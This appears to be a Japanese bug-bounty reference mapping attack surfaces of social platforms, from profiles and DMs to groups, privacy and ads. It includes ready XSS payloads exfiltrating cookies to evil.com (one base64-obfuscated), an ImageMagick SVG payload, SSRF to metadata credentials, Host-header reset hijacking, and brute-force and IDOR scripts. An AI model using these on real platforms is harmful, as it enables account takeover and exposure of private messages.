# ソーシャルプラットフォーム/SNS 攻撃面マップ

## 概要

ソーシャルプラットフォームは、ユーザー間のインタラクションを中心とした多機能アプリケーション。プロフィール、投稿、メッセージング、フォロー/フレンド関係、通知、グループなど多数の機能が複雑に連携しており、プライバシー設定の不備が大量のユーザーデータ漏洩に直結する。DM 漏洩や非公開コンテンツへのアクセスは高額報奨金の対象。

## 主要機能コンポーネント

- ユーザープロフィール（名前、bio、アバター、リンク）
- フォロー/フレンド（リクエスト、承認、ブロック、ミュート）
- 投稿/コメント（テキスト、メディア、リンク、リアクション）
- メッセージング（DM、グループチャット、ファイル共有）
- 通知（プッシュ、メール、アプリ内）
- グループ/コミュニティ（公開、非公開、招待制）
- コンテンツ共有（リポスト、引用、埋め込み）
- プライバシー設定（公開範囲、ブロック、表示制限）
- 検索/推薦（ユーザー検索、コンテンツ検索、おすすめ）
- 広告/収益化（広告配信、クリエイター収益）

---

## 攻撃面マップ（機能別）

### 1. プロフィール

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| Stored XSS (名前/bio) | プロフィールフィールドへの XSS 埋め込み | display_name に `"><img src=x onerror=alert(document.domain)>` を設定 |
| Stored XSS (URL/リンク) | ウェブサイトフィールドに javascript: スキーム | website に `javascript:alert(1)` を設定 |
| プロフィール画像 SSRF | 画像 URL を内部サービスに向ける | avatar_url に `http://169.254.169.254/latest/meta-data/` を指定 |
| プロフィール画像 RCE | 画像処理ライブラリの脆弱性 | ImageMagick payload を含む SVG/MVG ファイルをアップロード |
| 他ユーザープロフィール編集 IDOR | 別ユーザーのプロフィールを改竄 | PUT /api/users/{other_user_id}/profile に自分のトークンで送信 |
| メールアドレス変更 IDOR | 別ユーザーのメールを変更 → ATO | PUT /api/users/{other_user_id}/email を試行 |
| プロフィール画像のメタデータ漏洩 | EXIF 情報 (GPS座標) がストリップされない | EXIF GPS 付き画像をアップロード → ダウンロード → exiftool で確認 |

```http
# プロフィール XSS テスト
PUT /api/users/me/profile HTTP/1.1
Host: social.example.com
Authorization: Bearer <token>
Content-Type: application/json

{
  "display_name": "test<script>fetch('https://evil.com/'+document.cookie)</script>",
  "bio": "Normal bio <img src=x onerror=alert(1)>",
  "website": "javascript:alert(document.domain)//https://",
  "location": "Tokyo\"><svg/onload=alert(1)>"
}

# プロフィール画像 SSRF テスト
PUT /api/users/me/avatar HTTP/1.1
Content-Type: application/json

{"avatar_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}

# ImageMagick RCE (SVG payload)
# upload_avatar.svg:
# <svg xmlns="http://www.w3.org/2000/svg">
#   <image href="https://evil.com/x.svg" />
#   <foreignObject>
#     <![CDATA[
#       push graphic-context
#       viewbox 0 0 640 480
#       image over 0,0 0,0 'https://evil.com/shell.php'
#       pop graphic-context
#     ]]>
#   </foreignObject>
# </svg>
```

### 2. 投稿/コメント

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| Stored XSS | 投稿/コメント内の XSS | Markdown/HTML 入力フィールドに `[click](javascript:alert(1))` |
| Markdown インジェクション | Markdown パーサーの特殊構文悪用 | `![img](x "onerror=alert(1)")` や `[a](<javascript:alert(1)>)` |
| メディアアップロード EXIF 漏洩 | 画像の GPS 情報がストリップされない | GPS メタデータ付き画像を投稿 → 他ユーザーがダウンロード → exiftool |
| 投稿の公開範囲バイパス | 非公開投稿へのアクセス | API で直接 GET /api/posts/{private_post_id} |
| 他ユーザーの投稿編集 IDOR | 別ユーザーの投稿を改竄 | PUT /api/posts/{other_user_post_id} |
| 他ユーザーの投稿削除 IDOR | 別ユーザーの投稿を削除 | DELETE /api/posts/{other_user_post_id} |
| リンクプレビュー SSRF | OGP取得時に内部サービスにアクセス | 投稿本文に `http://127.0.0.1:8080/admin` のリンクを含める |
| コメント数/いいね数操作 | レースコンディションによる二重カウント | 並列リクエストで同じ投稿に複数回いいね |

```http
# Stored XSS (Markdown) テスト
POST /api/posts HTTP/1.1
Content-Type: application/json
Authorization: Bearer <token>

{
  "content": "Check this [link](javascript:alert(document.cookie))",
  "visibility": "public"
}

# 公開範囲バイパステスト
# 1. ユーザーA が非公開投稿を作成
POST /api/posts HTTP/1.1
Authorization: Bearer <user_a_token>
{"content": "secret post", "visibility": "private"}
# → post_id: "post_12345"

# 2. ユーザーB がその投稿に直接アクセス
GET /api/posts/post_12345 HTTP/1.1
Authorization: Bearer <user_b_token>
# 200 が返れば公開範囲バイパス

# リンクプレビュー SSRF テスト
POST /api/posts HTTP/1.1
{"content": "See http://169.254.169.254/latest/meta-data/"}
# サーバーが OGP 情報取得のためにアクセスするか確認
```

### 3. メッセージング (DM)

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| 他ユーザーの DM 閲覧 IDOR | 別ユーザーの会話を閲覧 | GET /api/conversations/{other_conversation_id}/messages |
| メッセージ送信の認可不備 | ブロック相手にメッセージ送信 | ブロックされたユーザーのトークンで POST /api/messages |
| メッセージ削除/編集の認可不備 | 他ユーザーが送信したメッセージを編集 | PUT /api/messages/{other_user_message_id} |
| ファイル添付の悪用 | DM のファイル共有 URL が認証なしでアクセス可能 | 共有ファイル URL を未認証でアクセス |
| メッセージの既読状態操作 | 他ユーザーのメッセージを既読にする | POST /api/messages/{id}/read を他ユーザーのメッセージで |
| タイピングインジケーター漏洩 | 誰がいつタイプしているかの情報漏洩 | WebSocket で他人の会話のタイピング通知を受信 |

```http
# DM IDOR テスト
# 1. 自分の conversation_id を取得
GET /api/conversations HTTP/1.1
Authorization: Bearer <my_token>
# → [{"id": "conv_100"}, {"id": "conv_101"}]

# 2. conversation_id をインクリメントして他ユーザーの DM を閲覧
GET /api/conversations/conv_102/messages HTTP/1.1
Authorization: Bearer <my_token>
# 200 + 他ユーザーのメッセージ → Critical IDOR

# 3. メッセージ添付ファイルのアクセス制御テスト
# DM で共有されたファイルの URL を取得
# https://cdn.social.example.com/attachments/abc123/secret.pdf
# → 未認証でアクセスできるか確認
curl -s "https://cdn.social.example.com/attachments/abc123/secret.pdf" -o /dev/null -w "%{http_code}"
```

### 4. フォロー/フレンド

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| ブロック機能バイパス | ブロックされた相手のプロフィール/投稿を閲覧 | API で直接アクセス、別アカウント経由 |
| 非公開アカウントの閲覧 | フォロー承認なしで非公開投稿を閲覧 | API で直接 GET /api/users/{private_user}/posts |
| フォロワー数操作 | レースコンディションで同一ユーザーを複数回フォロー | 並列 POST /api/users/{id}/follow |
| 強制フォロー | 他ユーザーに無断で自分をフォローさせる | POST /api/users/{victim}/follow を攻撃者トークンで (パラメータ操作) |
| フォローリクエスト承認バイパス | 承認なしでフォロー関係を成立 | フォローリクエスト後、直接 POST /api/follow-requests/{id}/approve |
| ミュート/ブロックリスト漏洩 | 他ユーザーのブロックリストを閲覧 | GET /api/users/{other_user}/blocked |

```http
# 非公開アカウントバイパステスト
# 1. 非公開アカウントの投稿一覧を直接取得
GET /api/users/private_user_123/posts HTTP/1.1
Authorization: Bearer <non_follower_token>

# 2. 非公開アカウントのフォロワー一覧を取得
GET /api/users/private_user_123/followers HTTP/1.1
Authorization: Bearer <non_follower_token>

# 3. GraphQL での非公開情報取得
POST /graphql HTTP/1.1
Content-Type: application/json
Authorization: Bearer <non_follower_token>

{
  "query": "{ user(id: \"private_user_123\") { posts { edges { node { content } } } } }"
}

# ブロックバイパステスト
# ブロックされたユーザーのトークンで API 直接アクセス
GET /api/users/blocker_user/profile HTTP/1.1
Authorization: Bearer <blocked_user_token>
```

### 5. 通知

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| 他ユーザーの通知閲覧 | 別ユーザーの通知を取得 | GET /api/users/{other_user_id}/notifications |
| 通知設定の操作 | 別ユーザーの通知設定を変更 | PUT /api/users/{other_user_id}/notification-settings |
| プッシュ通知の内容漏洩 | プッシュ通知に DM 本文が含まれる | プッシュ通知のペイロードを確認 (Firebase/APNs) |
| 通知スパム | 大量の通知を送りつけるレートリミット不備 | 短時間に大量のいいね/フォロー/メンション |
| 通知からの情報漏洩 | 非公開アカウントのアクションが通知で可視化 | 非公開ユーザーが「いいね」→ 通知で非公開ユーザーの存在が判明 |

```http
# 通知 IDOR テスト
GET /api/notifications?user_id=other_user_123 HTTP/1.1
Authorization: Bearer <my_token>

# 通知設定変更 IDOR
PUT /api/users/other_user_123/notification-settings HTTP/1.1
Authorization: Bearer <my_token>
Content-Type: application/json

{"email_notifications": false, "push_notifications": false}
```

### 6. グループ/コミュニティ

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| 非公開グループへの不正参加 | 招待/承認なしでグループに参加 | POST /api/groups/{private_group_id}/join |
| 管理者権限の奪取 | 自分をグループ管理者に昇格 | PUT /api/groups/{id}/members/{my_id} に role=admin |
| 非公開グループの投稿閲覧 | メンバー外がグループ投稿を閲覧 | GET /api/groups/{private_group_id}/posts |
| 招待リンクの悪用 | 期限切れ/取り消し済みリンクの再利用 | 古い招待リンクでアクセス |
| グループメンバーリスト漏洩 | 非公開グループのメンバーを列挙 | GET /api/groups/{private_group_id}/members |
| グループ設定変更の認可不備 | 一般メンバーがグループ設定を変更 | PUT /api/groups/{id}/settings をメンバー権限で実行 |

```http
# 非公開グループバイパステスト
# 1. 非公開グループへの直接参加
POST /api/groups/private_group_456/join HTTP/1.1
Authorization: Bearer <non_member_token>

# 2. 非公開グループの投稿閲覧
GET /api/groups/private_group_456/posts HTTP/1.1
Authorization: Bearer <non_member_token>

# 3. 管理者権限奪取
PUT /api/groups/group_789/members/my_user_id HTTP/1.1
Authorization: Bearer <member_token>
Content-Type: application/json

{"role": "admin"}

# 4. 招待リンク列挙
# https://social.example.com/groups/invite/ABCD1234
# invite_code をブルートフォース
for CODE in $(python3 -c "import itertools,string; [print(''.join(c)) for c in itertools.product(string.ascii_uppercase+string.digits, repeat=4)]" | head -1000); do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://social.example.com/groups/invite/$CODE")
  if [[ "$STATUS" == "200" ]]; then
    echo "[FOUND] Invite code: $CODE"
  fi
done
```

### 7. プライバシー設定

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| API 直接アクセスでの設定バイパス | Web UI では見えないがAPIでは返る | プライバシー設定後、API で直接データ取得 |
| ブロックユーザーからの閲覧 | ブロック設定がサーバーサイドで不完全 | ブロック後、API 経由で相手のデータを取得 |
| プライバシー設定の race condition | 設定変更中に旧設定でデータが返る | 設定変更リクエストと同時にデータ取得 |
| 公開範囲の一括変更不備 | 過去の投稿に新しい設定が適用されない | 全投稿を非公開に変更 → 古い投稿が公開のまま |
| 削除済みコンテンツの残存 | 削除したはずの投稿/画像が CDN に残る | 投稿を削除後、直接 URL でアクセス |

```http
# プライバシー設定バイパステスト
# 1. ユーザーが「メールアドレスを非公開」に設定
PUT /api/users/me/privacy HTTP/1.1
{"email_visibility": "private"}

# 2. 別ユーザーが API で取得
GET /api/users/target_user/profile HTTP/1.1
Authorization: Bearer <other_user_token>
# レスポンスに email フィールドが含まれるか確認

# 3. GraphQL での漏洩確認
POST /graphql HTTP/1.1
{
  "query": "{ user(username: \"target\") { email phone dateOfBirth } }"
}

# 削除済みコンテンツ残存テスト
# 1. 投稿を作成し、画像 URL を記録
# https://cdn.social.example.com/posts/img_abc123.jpg
# 2. 投稿を削除
# 3. 画像 URL に直接アクセス
curl -s -o /dev/null -w "%{http_code}" \
  "https://cdn.social.example.com/posts/img_abc123.jpg"
# 200 → 削除済み画像がCDNに残存
```

### 8. 検索/推薦

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| ユーザー列挙 | メール/電話番号からアカウントの存在確認 | POST /api/users/lookup?email=test@example.com |
| メールアドレスからのアカウント特定 | 連絡先アップロード機能の悪用 | アドレス帳同期 API に大量のメールを送信 |
| GraphQL introspection | スキーマ全体の漏洩 | POST /graphql に `{__schema{types{name fields{name}}}}` |
| 検索結果のプライバシーバイパス | 非公開アカウントが検索結果に表示 | 様々な検索クエリで非公開ユーザーが返るか確認 |
| ユーザー推薦からの情報漏洩 | 推薦アルゴリズムがソーシャルグラフを漏洩 | 「おすすめユーザー」から特定ユーザーの友人関係を推測 |

```http
# ユーザー列挙テスト
# レスポンスの差異からアカウント存在を判定
# 存在する: {"exists": true} or 200 OK
# 存在しない: {"exists": false} or 404
POST /api/users/check HTTP/1.1
Content-Type: application/json

{"email": "target@example.com"}

# 連絡先アップロードの悪用
POST /api/contacts/sync HTTP/1.1
Content-Type: application/json

{
  "contacts": [
    {"email": "ceo@target-corp.com"},
    {"email": "cto@target-corp.com"},
    {"email": "admin@target-corp.com"},
    {"phone": "+81901234567"}
  ]
}
# レスポンスにマッチしたユーザーが返る → アカウント存在確認

# GraphQL introspection
POST /graphql HTTP/1.1
Content-Type: application/json

{
  "query": "{__schema{queryType{name}mutationType{name}types{name kind fields{name type{name kind}}}}}"
}
```

### 9. 広告/収益化

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| 広告費操作 | 広告入札額の改竄 | PUT /api/ads/{id} で bid_amount を 0.001 に |
| インプレッション水増し | 自動化による広告表示カウント増加 | スクリプトで広告エンドポイントを大量にリクエスト |
| 広告主情報漏洩 | 他の広告主のキャンペーン情報閲覧 | GET /api/ads/campaigns/{other_campaign_id} |
| クリエイター収益操作 | 他クリエイターの収益設定を変更 | PUT /api/creators/{other_id}/payout |
| 広告ターゲティング情報漏洩 | 広告ターゲティング設定から個人情報推測 | 広告管理画面 API でオーディエンス詳細を取得 |
| 報酬の二重受け取り | レースコンディションで報酬を複数回請求 | 並列 POST /api/creators/payout/claim |

```http
# 広告主情報 IDOR テスト
GET /api/ads/campaigns/campaign_other_456 HTTP/1.1
Authorization: Bearer <my_advertiser_token>

# 収益操作テスト
PUT /api/creators/other_creator_id/payout HTTP/1.1
Authorization: Bearer <my_token>
Content-Type: application/json

{"payout_account": "attacker_bank_account_id"}
```

---

## 優先テスト項目

| # | テスト項目 | Priority | 期待される影響度 |
|---|-----------|----------|----------------|
| 1 | DM/メッセージの IDOR (他ユーザーの DM 閲覧) | Critical | プライベート情報漏洩 |
| 2 | 非公開アカウントの投稿閲覧バイパス (API直接アクセス) | Critical | プライバシー侵害 |
| 3 | プロフィール編集 IDOR (他ユーザーのプロフィール改竄) | Critical | アカウント改竄 |
| 4 | 投稿/コメントの Stored XSS | High | 大量ユーザーへの影響 |
| 5 | GraphQL introspection + 過剰なデータ返却 | High | スキーマ漏洩 + データ漏洩 |
| 6 | メッセージ添付ファイルの認証なしアクセス | High | プライベートファイル漏洩 |
| 7 | ブロック機能バイパス (API 経由) | High | ハラスメント防止機能の無効化 |
| 8 | 非公開グループへの不正参加/閲覧 | High | グループプライバシー侵害 |
| 9 | ユーザー列挙 (メール/電話番号 → アカウント特定) | High | プライバシー + ATO チェーン |
| 10 | リンクプレビュー SSRF | High | 内部ネットワークアクセス |
| 11 | プロフィール画像アップロード SSRF/RCE | High | サーバーサイド攻撃 |
| 12 | メールアドレス変更 IDOR → ATO | Critical | アカウント乗っ取り |
| 13 | グループ管理者権限奪取 | High | グループ乗っ取り |
| 14 | 他ユーザーの投稿削除 IDOR | High | コンテンツ破壊 |
| 15 | 削除済みコンテンツの CDN 残存 | Medium | プライバシー侵害 |
| 16 | 通知からの情報漏洩 (非公開ユーザーのアクション) | Medium | メタデータ漏洩 |
| 17 | フォロワー数操作 (race condition) | Medium | プラットフォーム信頼性 |
| 18 | 連絡先アップロードによる大規模アカウント列挙 | High | プライバシー (Facebook事例) |
| 19 | プライバシー設定変更後の旧データ残存 | Medium | 設定が意図通りに反映されない |
| 20 | Markdown/リッチテキストインジェクション | Medium | XSS/UI偽装 |
| 21 | 広告主情報 IDOR | Medium | ビジネス情報漏洩 |
| 22 | クリエイター収益操作 | High | 金銭的影響 |

---

## ソーシャル特有の攻撃

### ソーシャルグラフの漏洩

```
ソーシャルグラフ = 「誰が誰をフォローしているか」の関係性データ。
政治活動家、ジャーナリスト、内部告発者にとっては関係性の
漏洩自体が生命に関わるリスクとなる。

攻撃パターン:
1. フォロー/フォロワーリストの非認証アクセス
2. 「共通のフォロー」機能からの推測
3. 「おすすめユーザー」からの関係性推測
4. 「いいね」「コメント」のアクティビティからの推測
```

```http
# フォロー関係の列挙テスト
# 非公開アカウントのフォロワー/フォロイーを取得
GET /api/users/private_user/followers?page=1&per_page=100 HTTP/1.1
Authorization: Bearer <non_follower_token>

GET /api/users/private_user/following?page=1&per_page=100 HTTP/1.1
Authorization: Bearer <non_follower_token>

# 「共通のフォロー」API の悪用
GET /api/users/target_user/mutual-friends HTTP/1.1
Authorization: Bearer <any_token>
# → ターゲットの友人関係が間接的に漏洩

# 「おすすめユーザー」からの推測
GET /api/users/me/suggestions HTTP/1.1
Authorization: Bearer <token>
# → 推薦アルゴリズムが特定ユーザーのフォロー関係に基づいている場合、
#    推薦結果から関係性を推測可能
```

### プライベートコンテンツの間接的漏洩

```
非公開コンテンツに直接アクセスできなくても、
メタデータから間接的に情報を推測できる場合がある。

攻撃パターン:
1. いいね数/コメント数の変動からコンテンツの存在を推測
2. タイムスタンプのパターンからアクティビティを推測
3. ユーザーIDの連番からアカウント総数を推測
4. 投稿IDの連番から投稿頻度を推測
5. リアクション/投票の集計値からコンテンツの傾向を推測
```

```http
# 間接的漏洩テスト
# 1. 非公開アカウントの投稿数を取得
GET /api/users/private_user/stats HTTP/1.1
# {"post_count": 142, "follower_count": 89, "following_count": 56}
# → 投稿数の変動を監視すれば投稿タイミングが分かる

# 2. 非公開投稿のいいね数を取得
GET /api/posts/private_post_123/reactions/count HTTP/1.1
# {"like_count": 5, "comment_count": 3}
# → 直接投稿を見れなくても反応数は取得可能

# 3. 投稿IDの連番からタイミングを推測
# post_10000 が 2025-01-01 に作成
# post_10050 が 2025-01-02 に作成
# → 1日50投稿のペースと推測可能
```

### アカウント乗っ取りチェーン (メール列挙 → パスワードリセット → ATO)

```
典型的なATOチェーン:
1. ユーザー列挙: メールアドレスの存在確認
2. パスワードリセット: リセットフローの脆弱性を悪用
3. アカウント乗っ取り: 認証情報の奪取

各ステップの詳細:
```

```http
# Step 1: ユーザー列挙
# ログインフォームのエラーメッセージ差異
POST /api/auth/login HTTP/1.1
{"email": "exists@example.com", "password": "wrong"}
# → "Invalid password" (アカウント存在確認)

POST /api/auth/login HTTP/1.1
{"email": "notexists@example.com", "password": "wrong"}
# → "Account not found" (存在しない)

# パスワードリセットのエラー差異
POST /api/auth/forgot-password HTTP/1.1
{"email": "exists@example.com"}
# → "Reset email sent" (存在確認)

POST /api/auth/forgot-password HTTP/1.1
{"email": "notexists@example.com"}
# → "If account exists, reset email sent" (安全な実装)
# → "Account not found" (脆弱)

# Step 2: パスワードリセットの悪用
# Host ヘッダーインジェクション
POST /api/auth/forgot-password HTTP/1.1
Host: evil.com
{"email": "victim@example.com"}
# → リセットリンクが https://evil.com/reset?token=xxx になる

# リセットトークンの推測
# 短いトークン、タイムスタンプベース、連番 → ブルートフォース可能

# Step 3: ATO完了
POST /api/auth/reset-password HTTP/1.1
{"token": "stolen_reset_token", "new_password": "attacker_password"}
```

### ソーシャルエンジニアリング連携

```
プラットフォーム機能を悪用したソーシャルエンジニアリング:

1. プロフィール偽装
   - 公式アカウントと似た名前/アバターを設定
   - 認証バッジの偽造 (CSS/Unicode トリック)
   - display_name に Unicode RLO (Right-to-Left Override) を使用

2. フィッシングリンクの投稿
   - リンクプレビューの操作 (OGP メタデータの改竄)
   - URL 短縮サービス経由のリダイレクト
   - ホモグラフ攻撃: lоgin.example.com (キリル文字 о)

3. DM を利用した標的型攻撃
   - 信頼関係のある相手からの DM に見せかける
   - ファイル添付の悪用 (マルウェア配布)
```

---

## 検出ロジック

### ソーシャルプラットフォームの特定

```bash
# 特徴的なエンドポイントの確認
SOCIAL_INDICATORS=(
  "/api/users/me/followers"
  "/api/users/me/following"
  "/api/feed"
  "/api/timeline"
  "/api/posts"
  "/api/conversations"
  "/api/messages"
  "/api/notifications"
  "/api/groups"
  "/api/stories"
  "/graphql"
  "/api/v1/accounts"          # Mastodon
  "/api/v1/statuses"          # Mastodon
  "/api/v2/search"
)

for PATH in "${SOCIAL_INDICATORS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com$PATH")
  if [[ "$STATUS" != "404" && "$STATUS" != "000" ]]; then
    echo "[FOUND] $PATH → HTTP $STATUS"
  fi
done
```

### プライバシー設定の列挙

```bash
# プライバシー関連のエンドポイント探索
PRIVACY_ENDPOINTS=(
  "/api/privacy/settings"
  "/api/users/me/privacy"
  "/api/users/me/blocked"
  "/api/users/me/muted"
  "/api/settings/privacy"
  "/api/account/privacy"
)

for PATH in "${PRIVACY_ENDPOINTS[@]}"; do
  RESP=$(curl -s -w "\n%{http_code}" "https://target.com$PATH" \
    -H "Authorization: Bearer $TOKEN")
  STATUS=$(echo "$RESP" | tail -1)
  if [[ "$STATUS" == "200" ]]; then
    echo "[FOUND] $PATH → HTTP $STATUS"
    echo "$RESP" | head -5
  fi
done
```

---

## テスト手順テンプレート

### Phase 1: アカウント準備

```
前提条件:
- アカウント A: 公開プロフィール (攻撃者)
- アカウント B: 非公開プロフィール (被害者)
- アカウント C: アカウント B のフォロワー
- アカウント A は アカウント B をフォローしていない
- アカウント B は アカウント A をブロック済み

テストデータ:
- アカウント B に非公開投稿を作成
- アカウント B で DM 会話を作成 (アカウント C と)
- アカウント B を非公開グループに参加させる
```

### Phase 2: プライバシーバイパステスト

```python
import requests

BASE = "https://social.example.com/api"
ATTACKER_TOKEN = "token_account_a"
VICTIM_USER_ID = "user_b_id"
VICTIM_POST_ID = "post_b_123"
VICTIM_CONV_ID = "conv_b_456"
VICTIM_GROUP_ID = "group_private_789"

HEADERS = {"Authorization": f"Bearer {ATTACKER_TOKEN}"}

# プライバシーバイパス 一括テスト
tests = [
    ("GET", f"/users/{VICTIM_USER_ID}/profile", "プロフィール閲覧"),
    ("GET", f"/users/{VICTIM_USER_ID}/posts", "投稿一覧"),
    ("GET", f"/users/{VICTIM_USER_ID}/followers", "フォロワー一覧"),
    ("GET", f"/users/{VICTIM_USER_ID}/following", "フォロイー一覧"),
    ("GET", f"/posts/{VICTIM_POST_ID}", "非公開投稿"),
    ("GET", f"/conversations/{VICTIM_CONV_ID}/messages", "DM閲覧"),
    ("GET", f"/groups/{VICTIM_GROUP_ID}/posts", "非公開グループ投稿"),
    ("GET", f"/groups/{VICTIM_GROUP_ID}/members", "非公開グループメンバー"),
    ("GET", f"/users/{VICTIM_USER_ID}/blocked", "ブロックリスト"),
    ("GET", f"/users/{VICTIM_USER_ID}/notifications", "通知"),
    ("GET", f"/users/{VICTIM_USER_ID}/stats", "アクティビティ統計"),
]

for method, path, desc in tests:
    resp = requests.request(method, f"{BASE}{path}", headers=HEADERS)
    if resp.status_code == 200:
        print(f"[CRITICAL] {desc}: {method} {path} → {resp.status_code}")
        print(f"  Body: {resp.text[:200]}")
    elif resp.status_code == 403:
        print(f"[OK] {desc}: 適切にブロック")
    elif resp.status_code == 404:
        print(f"[OK] {desc}: リソース非公開 (404)")
    else:
        print(f"[INFO] {desc}: {resp.status_code}")
```

### Phase 3: IDOR テスト (データ変更系)

```python
# 他ユーザーのデータを変更できるか
mutation_tests = [
    ("PUT", f"/users/{VICTIM_USER_ID}/profile",
     {"display_name": "hacked"}, "プロフィール編集"),
    ("DELETE", f"/posts/{VICTIM_POST_ID}",
     None, "投稿削除"),
    ("PUT", f"/posts/{VICTIM_POST_ID}",
     {"content": "modified"}, "投稿編集"),
    ("POST", f"/groups/{VICTIM_GROUP_ID}/join",
     None, "非公開グループ参加"),
    ("PUT", f"/groups/{VICTIM_GROUP_ID}/members/attacker_id",
     {"role": "admin"}, "グループ管理者昇格"),
    ("POST", f"/users/{VICTIM_USER_ID}/follow",
     None, "ブロック中のフォロー"),
]

for method, path, body, desc in mutation_tests:
    resp = requests.request(
        method, f"{BASE}{path}",
        headers=HEADERS,
        json=body
    )
    if resp.status_code in (200, 201, 204):
        print(f"[CRITICAL] {desc}: {method} {path} → {resp.status_code}")
    else:
        print(f"[OK] {desc}: {resp.status_code}")
```

### Phase 4: XSS テスト

```bash
# プロフィール XSS ペイロード
XSS_PAYLOADS=(
  '"><img src=x onerror=alert(document.domain)>'
  '<svg onload=alert(1)>'
  'javascript:alert(1)'
  '"><script>alert(1)</script>'
  '<img src="x" onerror="fetch(atob(\"aHR0cHM6Ly9ldmlsLmNvbS8=\")+document.cookie)">'
)

for PAYLOAD in "${XSS_PAYLOADS[@]}"; do
  # プロフィール名
  curl -s -X PUT "https://social.example.com/api/users/me/profile" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"display_name\": \"$PAYLOAD\"}"

  # 投稿
  curl -s -X POST "https://social.example.com/api/posts" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"content\": \"$PAYLOAD\"}"

  # コメント
  curl -s -X POST "https://social.example.com/api/posts/some_post/comments" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"text\": \"$PAYLOAD\"}"
done
```

---

## 報奨金傾向

| カテゴリ | 影響度 | 報奨金レンジ |
|---------|--------|-------------|
| DM/メッセージ漏洩 (IDOR) | Critical | $10,000 - $50,000+ |
| 非公開アカウントの投稿閲覧バイパス | High-Critical | $5,000 - $30,000 |
| プロフィール編集/アカウント設定変更 IDOR | Critical | $5,000 - $25,000 |
| ソーシャルグラフの大規模漏洩 | High | $5,000 - $20,000 |
| Stored XSS (投稿/プロフィール) | High | $3,000 - $15,000 |
| ブロック機能バイパス | Medium-High | $2,000 - $10,000 |
| 大規模ユーザー列挙 (連絡先同期悪用) | High | $5,000 - $20,000 |
| プロフィール画像 SSRF → 内部アクセス | High | $3,000 - $15,000 |
| 非公開グループへの不正アクセス | High | $3,000 - $15,000 |
| GraphQL 過剰データ返却 | Medium-High | $2,000 - $10,000 |
| 通知 IDOR | Medium | $1,000 - $5,000 |
| フォロワー数操作 (race condition) | Low | $500 - $2,000 |
| 削除済みコンテンツ CDN 残存 | Medium | $1,000 - $5,000 |
| メールアドレス変更 IDOR → ATO | Critical | $10,000 - $50,000+ |
| 広告主情報漏洩 | Medium | $1,000 - $5,000 |

### レポートのコツ

```
1. プライバシー影響を強調
   "この脆弱性により、攻撃者は非公開アカウントの全 DM を
    認証なしで閲覧可能です。プラットフォームの [X万] ユーザーが影響を受けます"

2. 規制面の影響に言及
   GDPR (EU), CCPA (California), APPI (日本) 等の
   プライバシー規制違反のリスクを明記

3. 過去の類似事例を引用
   - Facebook: 5.33億ユーザーの電話番号漏洩 (2021)
   - Twitter: 540万アカウントの情報漏洩 (2022, CVE-2021-40845)
   - Instagram: 連絡先同期による大規模列挙
   - LinkedIn: 7億ユーザーのスクレイピング (2021)

4. 攻撃の自動化可能性を示す
   "この脆弱性は自動化可能であり、攻撃者はスクリプトで
    全ユーザーの [データ種類] を短時間で収集可能です"
```

---

## 関連リファレンス

- `references/attack_patterns/idor_patterns.md` - IDOR 手法全般
- `references/attack_patterns/xs_leak_patterns.md` - XS-Leak (クロスサイト情報漏洩)
- `references/attack_patterns/graphql_patterns.md` - GraphQL 攻撃パターン
- `references/attack_patterns/race_condition_patterns.md` - レースコンディション
- `references/attack_patterns/ssrf_patterns.md` - SSRF 攻撃パターン
- `references/app_archetypes/saas_multi_tenant.md` - SaaS マルチテナント
